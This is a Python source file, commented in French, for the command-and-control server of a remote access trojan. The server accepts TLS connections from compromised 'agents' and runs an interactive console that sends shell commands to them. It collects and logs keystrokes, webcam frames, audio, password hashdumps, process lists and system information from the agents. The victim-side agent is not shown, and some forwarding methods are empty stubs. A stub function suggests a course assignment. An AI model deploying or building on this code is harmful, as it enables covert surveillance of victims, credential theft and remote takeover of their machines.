import socket
import ssl
import threading
import json
import struct
import logging
import time
from datetime import datetime
from typing import Dict, Optional, List
import queue
import os
import uuid

# Configuration du logger persistant
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    handlers=[logging.FileHandler("server.log"), logging.StreamHandler()],
)
logger = logging.getLogger(__name__)


def preflight_bda627():
    """Fonction utilitaire obligatoire demandée par le sujet."""


class PersistentLogger:
    """Gestionnaire de logs persistants avec rotation."""

    def __init__(self, log_file: str = "server_logs.log"):
        self.log_file = log_file
        self.logs = []
        self.max_logs = 10000
        self._load_logs()

    def _load_logs(self):
        """Charge les logs existants depuis le fichier."""
        try:
            if os.path.exists(self.log_file):
                with open(self.log_file, "r") as f:
                    self.logs = f.readlines()
                logger.info(f"{len(self.logs)} logs chargés depuis {self.log_file}")
        except Exception as e:
            logger.error(f"Erreur chargement logs: {e}")

    def log(self, message: str, level: str = "INFO"):
        """Ajoute un log et le sauvegarde."""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        log_entry = f"[{timestamp}] [{level}] {message}\n"

        self.logs.append(log_entry)

        # Rotation si trop de logs
        if len(self.logs) > self.max_logs:
            self.logs = self.logs[-self.max_logs :]

        # Sauvegarder périodiquement
        if len(self.logs) % 100 == 0:
            self._save_logs()

    def _save_logs(self):
        """Sauvegarde les logs dans le fichier."""
        try:
            with open(self.log_file, "w") as f:
                f.writelines(self.logs)
        except Exception as e:
            logger.error(f"Erreur sauvegarde logs: {e}")

    def get_recent_logs(self, count: int = 50) -> List[str]:
        """Récupère les derniers logs."""
        return self.logs[-count:]

    def clear_logs(self):
        """Efface tous les logs."""
        self.logs.clear()
        self._save_logs()


class Agent:
    def __init__(self, socket, address, identity_info):
        self.socket = socket
        self.address = address
        self.identity = identity_info
        self.last_activity = time.time()
        self.command_queue = queue.Queue()
        self.is_active = True
        self.thread = None
        self.session_id = str(uuid.uuid4())
        self.connected_since = datetime.now()
        self.commands_executed = 0
        self.data_transferred = 0
        self.lock = threading.Lock()

        # Gestion DoS basique
        self.request_count = 0
        self.request_timestamps = []
        self.max_requests_per_minute = 60

    def update_activity(self):
        """Met à jour l'activité de l'agent."""
        with self.lock:
            self.last_activity = time.time()
            self.request_count += 1

            # Nettoyage des timestamps anciens
            now = time.time()
            self.request_timestamps = [ts for ts in self.request_timestamps if now - ts < 60]
            self.request_timestamps.append(now)

            # Détection DoS basique
            if len(self.request_timestamps) > self.max_requests_per_minute:
                logger.warning(f"Agent {self.address} potentiellement en DoS")
                self.is_active = False

    def get_status(self) -> dict:
        """Retourne le statut actuel de l'agent."""
        return {
            "session_id": self.session_id,
            "address": self.address,
            "identity": self.identity,
            "last_activity": self.last_activity,
            "is_active": self.is_active,
            "connected_since": self.connected_since.strftime("%Y-%m-%d %H:%M:%S"),
            "commands_executed": self.commands_executed,
            "data_transferred": self.data_transferred,
            "request_rate": len(self.request_timestamps),
        }

    def send_json(self, data: dict) -> bool:
        """Envoie un dictionnaire sérialisé en JSON via la socket sécurisée."""
        try:
            self.update_activity()
            json_data = json.dumps(data).encode("utf-8")
            length = struct.pack(">I", len(json_data))
            self.socket.sendall(length + json_data)
            self.data_transferred += len(json_data)
            return True
        except Exception as e:
            logger.error(f"Erreur envoi JSON à {self.address}: {e}")
            self.is_active = False
            return False

    def receive_json(self) -> Optional[dict]:
        """Reçoit et désérialise un dictionnaire JSON depuis la socket sécurisée."""
        try:
            self.update_activity()
            length_data = self.socket.recv(4)
            if not length_data:
                return None
            length = struct.unpack(">I", length_data)[0]
            data = b""
            while len(data) < length:
                chunk = self.socket.recv(min(4096, length - len(data)))
                if not chunk:
                    break
                data += chunk
            self.data_transferred += len(data)
            return json.loads(data.decode("utf-8"))
        except Exception as e:
            logger.error(f"Erreur réception JSON de {self.address}: {e}")
            return None

    def get_health_status(self) -> dict:
        """Retourne l'état de santé de l'agent."""
        uptime = time.time() - self.last_activity
        status = "healthy"
        if uptime > 300:  # 5 minutes sans activité
            status = "inactive"
        elif uptime > 600:  # 10 minutes sans activité
            status = "dead"

        return {
            "status": status,
            "uptime_seconds": uptime,
            "last_seen": self.last_activity,
            "is_active": self.is_active,
        }


class RATServer:
    def __init__(self, host: str = "0.0.0.0", port: int = 8888):
        self.host = host
        self.port = port
        self.agents: Dict[str, Agent] = {}
        self.lock = threading.Lock()
        self.running = False
        self.server_socket = None
        self.ssl_server_socket = None
        self.ssl_context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        self.persistent_logger = PersistentLogger()
        self.sessions = {}  # Sessions interactives actives

        # Générer un certificat auto-signé pour le serveur
        try:
            pass

            # Créer un certificat temporaire
            cert_file, key_file = self._generate_cert()
            self.ssl_context.load_cert_chain(cert_file, key_file)
        except Exception as e:
            logger.warning(f"Erreur génération certificat: {e}, utilisation certificat basique")
            self.ssl_context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)

    def _generate_cert(self):
        """Génère un certificat auto-signé temporaire."""
        import tempfile
        import subprocess

        with tempfile.NamedTemporaryFile(delete=False, suffix=".crt") as cert_file:
            cert_path = cert_file.name

        with tempfile.NamedTemporaryFile(delete=False, suffix=".key") as key_file:
            key_path = key_file.name

        try:
            # Générer la clé privée
            subprocess.run(["openssl", "genrsa", "-out", key_path, "2048"], check=True, capture_output=True)

            # Générer le certificat
            subprocess.run(
                [
                    "openssl",
                    "req",
                    "-x509",
                    "-new",
                    "-nodes",
                    "-key",
                    key_path,
                    "-sha256",
                    "-days",
                    "365",
                    "-out",
                    cert_path,
                    "-subj",
                    "/CN=localhost",
                ],
                check=True,
                capture_output=True,
            )

            return cert_path, key_path

        except Exception as e:
            # Nettoyage en cas d'erreur
            for path in [cert_path, key_path]:
                try:
                    os.unlink(path)
                except Exception:
                    pass
            raise e

    def start(self):
        """Démarre le serveur RAT avec gestion des erreurs."""
        try:
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind((self.host, self.port))
            self.server_socket.listen(50)  # Augmenter la file d'attente

            # Envelopper la socket avec SSL
            self.ssl_server_socket = self.ssl_context.wrap_socket(self.server_socket, server_side=True)

            self.running = True
            logger.info(f"Serveur RAT en écoute sur {self.host}:{self.port}")
            print(f"[*] Listening on {self.port}...")

            # Thread de nettoyage des agents inactifs
            cleanup_thread = threading.Thread(target=self._cleanup_inactive_agents, daemon=True)
            cleanup_thread.start()

            # Boucle principale d'acceptation des connexions
            while self.running:
                try:
                    client_socket, address = self.ssl_server_socket.accept()
                    logger.info(f"Nouvelle connexion de {address}")
                    print("[+] Agent received !")

                    # Créer un thread pour gérer cet agent
                    agent_thread = threading.Thread(
                        target=self._handle_agent, args=(client_socket, address), daemon=True
                    )
                    agent_thread.start()

                except Exception as e:
                    if self.running:
                        logger.error(f"Erreur acceptation: {e}")
                        self.persistent_logger.log(f"Erreur acceptation: {e}", "ERROR")

        except Exception as e:
            logger.error(f"Erreur démarrage serveur: {e}")
            self.persistent_logger.log(f"Erreur démarrage serveur: {e}", "ERROR")
        finally:
            self.stop()

    def _cleanup_inactive_agents(self):
        """Nettoie les agents inactifs périodiquement."""
        while self.running:
            time.sleep(60)  # Vérifier toutes les minutes

            with self.lock:
                inactive_agents = []
                for agent_id, agent in self.agents.items():
                    if not agent.is_active or agent.get_health_status()["status"] == "dead":
                        inactive_agents.append(agent_id)

                for agent_id in inactive_agents:
                    self._remove_agent(agent_id)
                    self.persistent_logger.log(f"Agent inactif supprimé: {agent_id}")

    def _handle_agent(self, client_socket, address):
        """Gère la communication avec un agent spécifique."""
        agent_id = f"{address[0]}:{address[1]}"
        agent = None

        try:
            # Recevoir les informations d'identité
            identity_data = None
            for _ in range(10):  # Essayer plusieurs fois
                data = client_socket.recv(4096)
                if data:
                    try:
                        # Parser les données reçues
                        if data.startswith(b"{"):
                            identity_data = json.loads(data.decode("utf-8"))
                            break
                    except Exception:
                        continue
                time.sleep(0.1)

            if not identity_data:
                identity_data = {"hostname": "unknown", "os": "unknown"}

            # Créer l'objet agent
            agent = Agent(client_socket, address, identity_data)

            with self.lock:
                self.agents[agent_id] = agent

            self.persistent_logger.log(f"Agent {agent_id} connecté")
            print(f"[*] Agent {len(self.agents)} connected")

            # Thread principal pour recevoir les commandes
            while agent.is_active:
                try:
                    data = agent.receive_json()
                    if not data:
                        break

                    cmd_type = data.get("type")

                    if cmd_type == "keepalive_response":
                        agent.last_activity = time.time()
                    elif cmd_type == "shell_output":
                        # Forwarder vers la session interactive si active
                        self._forward_to_session(agent_id, data)
                    elif cmd_type == "keylog":
                        self.persistent_logger.log(f"Keylog from {agent_id}: {data.get('data', '')[:50]}...")
                    elif cmd_type == "keylog_batch":
                        self.persistent_logger.log(
                            f"Batch keylog from {agent_id}: {data.get('data', '')[:100]}..."
                        )
                    elif cmd_type == "webcam_frame":
                        # Forwarder vers la session qui stream
                        self._forward_webcam_frame(agent_id, data)
                    elif cmd_type == "audio_data":
                        # Forwarder vers la session qui enregistre
                        self._forward_audio_data(agent_id, data)
                    else:
                        # Afficher les réponses aux commandes
                        self._display_response(agent_id, data)

                    agent.last_activity = time.time()
                    agent.commands_executed += 1

                except Exception as e:
                    logger.error(f"Erreur communication avec {agent_id}: {e}")
                    self.persistent_logger.log(f"Erreur communication avec {agent_id}: {e}", "ERROR")
                    break

            # Nettoyage de l'agent
            self._remove_agent(agent_id)
            client_socket.close()

        except Exception as e:
            logger.error(f"Erreur gestion agent {address}: {e}")
            self.persistent_logger.log(f"Erreur gestion agent {address}: {e}", "ERROR")
            try:
                client_socket.close()
            except Exception:
                pass

    def _remove_agent(self, agent_id: str):
        """Supprime un agent déconnecté."""
        with self.lock:
            if agent_id in self.agents:
                del self.agents[agent_id]
                logger.info(f"Agent {agent_id} déconnecté")
                print(f"[-] Agent {agent_id} disconnected")
                self.persistent_logger.log(f"Agent {agent_id} déconnecté")

    def _forward_to_session(self, agent_id: str, data: dict):
        """Forward les données de shell vers la session interactive."""
        # Cette méthode serait implémentée dans l'interface interactive

    def _forward_webcam_frame(self, agent_id: str, data: dict):
        """Forward les frames webcam vers les sessions concernées."""

    def _forward_audio_data(self, agent_id: str, data: dict):
        """Forward les données audio vers les sessions concernées."""

    def _display_response(self, agent_id: str, data: dict):
        """Affiche les réponses des agents."""
        cmd_type = data.get("type")

        if cmd_type == "shell_output":
            print(f"\n--- Shell output from {agent_id} ---")
            print(data.get("stdout", ""))
            if data.get("stderr"):
                print(f"STDERR: {data['stderr']}")
            print(f"Return code: {data.get('returncode')}")
            print("--- End shell output ---\n")

        elif cmd_type == "network_info":
            print(f"\n--- Network info from {agent_id} ---")
            print(data.get("output", ""))
            print("--- End network info ---\n")

        elif cmd_type == "search_results":
            results = data.get("results", [])
            print(f"\n--- Search results from {agent_id} ({len(results)} found) ---")
            for result in results[:20]:  # Limiter l'affichage
                print(f"  {result}")
            if len(results) > 20:
                print(f"  ... et {len(results) - 20} autres résultats")
            print("--- End search results ---\n")

        elif cmd_type == "hashdump":
            print(f"\n--- Hashdump from {agent_id} ---")
            print(f"OS: {data.get('os')}")
            print(f"Data: {data.get('data', '')[:500]}")
            print(f"Note: {data.get('note', '')}")
            print("--- End hashdump ---\n")

        elif cmd_type == "error":
            print(f"\n[!] Error from {agent_id}: {data.get('message', '')}\n")

        elif cmd_type == "info":
            print(f"[+] Info from {agent_id}: {data.get('message', '')}")

        elif cmd_type == "processes":
            print(f"\n--- Processes from {agent_id} ({data.get('count', 0)} found) ---")
            for proc in data.get("processes", [])[:20]:
                print(
                    f"  PID: {proc['pid']:6d} | {proc['name']:20s} | CPU: {proc['cpu_percent']:5.1f}% | MEM: {proc['memory_mb']:8.1f}MB"
                )
            print("--- End processes ---\n")

        elif cmd_type == "system_info":
            print(f"\n--- System Info from {agent_id} ---")
            info = data.get("info", {})
            for key, value in info.items():
                print(f"  {key}: {value}")
            print("--- End system info ---\n")

        elif cmd_type in ["file_start", "file_end"]:
            # Gestion des transferts de fichiers
            pass

    def _send_to_agent(self, agent_id: str, data: dict) -> bool:
        """Envoie une donnée à un agent spécifique."""
        with self.lock:
            agent = self.agents.get(agent_id)

        if agent and agent.is_active:
            try:
                agent.send_json(data)
                return True
            except Exception as e:
                logger.error(f"Erreur envoi à {agent_id}: {e}")
                return False
        return False

    def list_agents(self):
        """Liste tous les agents connectés."""
        with self.lock:
            agents_list = list(self.agents.keys())

        if not agents_list:
            print("Aucun agent connecté")
        else:
            print(f"Agents connectés ({len(agents_list)}):")
            for i, agent_id in enumerate(agents_list, 1):
                agent = self.agents[agent_id]
                status = agent.get_health_status()
                print(
                    f"  [{i}] {agent_id} - {agent.identity.get('hostname', 'unknown')} ({status['status']})"
                )

        return agents_list

    def interact_agent(self, agent_id: str):
        """Interagit avec un agent spécifique."""
        with self.lock:
            agent = self.agents.get(agent_id)

        if not agent or not agent.is_active:
            print(f"Agent {agent_id} introuvable ou déconnecté")
            return

        # Créer une session interactive
        session_id = str(uuid.uuid4())
        self.sessions[session_id] = {"agent_id": agent_id, "started_at": datetime.now(), "commands": []}

        print(f"\nSession interactive {session_id[:8]} avec {agent_id}")
        print("Tapez 'exit' pour quitter la session")

        while session_id in self.sessions:
            try:
                command = input(f"rat {agent_id} > ").strip()

                if command.lower() == "exit":
                    break

                if not command:
                    continue

                # Envoyer la commande à l'agent
                self._send_to_agent(agent_id, {"type": "command", "command": command})

                # Ajouter à l'historique de la session
                self.sessions[session_id]["commands"].append(
                    {"command": command, "timestamp": datetime.now()}
                )

                # Note: Dans une implémentation complète, on attendrait la réponse
                # Ici on suppose que le serveur gère les réponses automatiquement

            except KeyboardInterrupt:
                break
            except EOFError:
                break

        # Nettoyer la session
        if session_id in self.sessions:
            del self.sessions[session_id]

        print(f"Session {session_id[:8]} terminée")

    def stop(self):
        """Arrête le serveur RAT proprement."""
        self.running = False

        # Fermer toutes les connexions
        with self.lock:
            for agent_id, agent in self.agents.items():
                try:
                    agent.socket.close()
                except Exception:
                    pass

        if self.server_socket:
            try:
                self.server_socket.close()
            except Exception:
                pass

        # Sauvegarder les logs finaux
        self.persistent_logger._save_logs()

        logger.info("Serveur RAT arrêté")
        print("\nServeur RAT arrêté")


class InteractiveShell:
    """Interface interactive pour le serveur RAT."""

    def __init__(self, server: RATServer):
        self.server = server
        self.current_agent = None
        self.running = True

    def run(self):
        """Démarre l'interface interactive."""
        print("\n" + "=" * 50)
        print("INTERFACE RAT - Remote Administration Tool")
        print("=" * 50)
        print("\nCommandes disponibles:")
        print("  help          - Affiche cette aide")
        print("  sessions      - Liste les agents connectés")
        print("  interact <id> - Interagit avec un agent spécifique")
        print("  status        - Statut des agents")
        print("  logs          - Affiche les logs persistants")
        print("  clear_logs    - Efface les logs")
        print("  exit          - Quitte le serveur")
        print("=" * 50 + "\n")

        while self.running:
            try:
                command = input("rat > ").strip()

                if not command:
                    continue

                parts = command.split(None, 1)
                cmd = parts[0].lower()
                args = parts[1] if len(parts) > 1 else ""

                if cmd == "help":
                    self.show_help()
                elif cmd == "sessions":
                    self.server.list_agents()
                elif cmd == "interact":
                    if args:
                        self.server.interact_agent(args)
                    else:
                        print("Usage: interact <agent_id>")
                elif cmd == "status":
                    self.show_status()
                elif cmd == "logs":
                    self.show_logs(args)
                elif cmd == "clear_logs":
                    self.clear_logs()
                elif cmd == "exit":
                    self.running = False
                else:
                    print(f"Commande inconnue: {cmd}")

            except KeyboardInterrupt:
                self.running = False
            except EOFError:
                self.running = False

        print("\nInterface interactive fermée")

    def show_help(self):
        """Affiche l'aide de l'interface interactive."""
        print("""
Commandes disponibles:
  help          - Affiche cette aide
  sessions      - Liste les agents connectés
  interact <id> - Interagit avec un agent spécifique
  status        - Statut détaillé des agents
  logs [count]  - Affiche les logs persistants (défaut: 50)
  clear_logs    - Efface tous les logs
  exit          - Quitte le serveur
        """)

    def show_status(self):
        """Affiche le statut détaillé des agents."""
        with self.server.lock:
            agents = list(self.server.agents.items())

        if not agents:
            print("Aucun agent connecté")
            return

        print(f"\nStatut des agents ({len(agents)} connectés):")
        print("-" * 80)

        for agent_id, agent in agents:
            status = agent.get_status()
            health = agent.get_health_status()
            print(f"Agent: {agent_id}")
            print(f"  Session ID: {status['session_id']}")
            print(f"  Hostname: {status['identity'].get('hostname', 'N/A')}")
            print(f"  OS: {status['identity'].get('os', 'N/A')}")
            print(f"  Adresse: {status['address']}")
            print(f"  Actif: {status['is_active']}")
            print(f"  Santé: {health['status']}")
            print(f"  Connecté depuis: {status['connected_since']}")
            print(f"  Commandes exécutées: {status['commands_executed']}")
            print(f"  Données transférées: {status['data_transferred']} bytes")
            print("-" * 80)

    def show_logs(self, count_str: str = "50"):
        """Affiche les logs persistants."""
        try:
            count = int(count_str) if count_str else 50
        except ValueError:
            count = 50

        logs = self.server.persistent_logger.get_recent_logs(count)

        if not logs:
            print("Aucun log disponible")
            return

        print(f"\n=== Derniers {count} logs ===")
        for log in logs:
            print(log.rstrip())
        print("=" * 40)

    def clear_logs(self):
        """Efface tous les logs."""
        self.server.persistent_logger.clear_logs()
        print("Logs effacés")


if __name__ == "__main__":
    import sys

    # Configuration par défaut
    HOST = "0.0.0.0"
    PORT = 8888

    if len(sys.argv) > 1:
        PORT = int(sys.argv[1])

    # Fonction utilitaire obligatoire
    preflight_bda627()

    # Démarrer le serveur
    server = RATServer(HOST, PORT)

    # Démarrer le serveur en arrière-plan
    server_thread = threading.Thread(target=server.start, daemon=True)
    server_thread.start()

    # Lancer l'interface interactive
    shell = InteractiveShell(server)
    shell.run()

    # Arrêt propre
    server.stop()
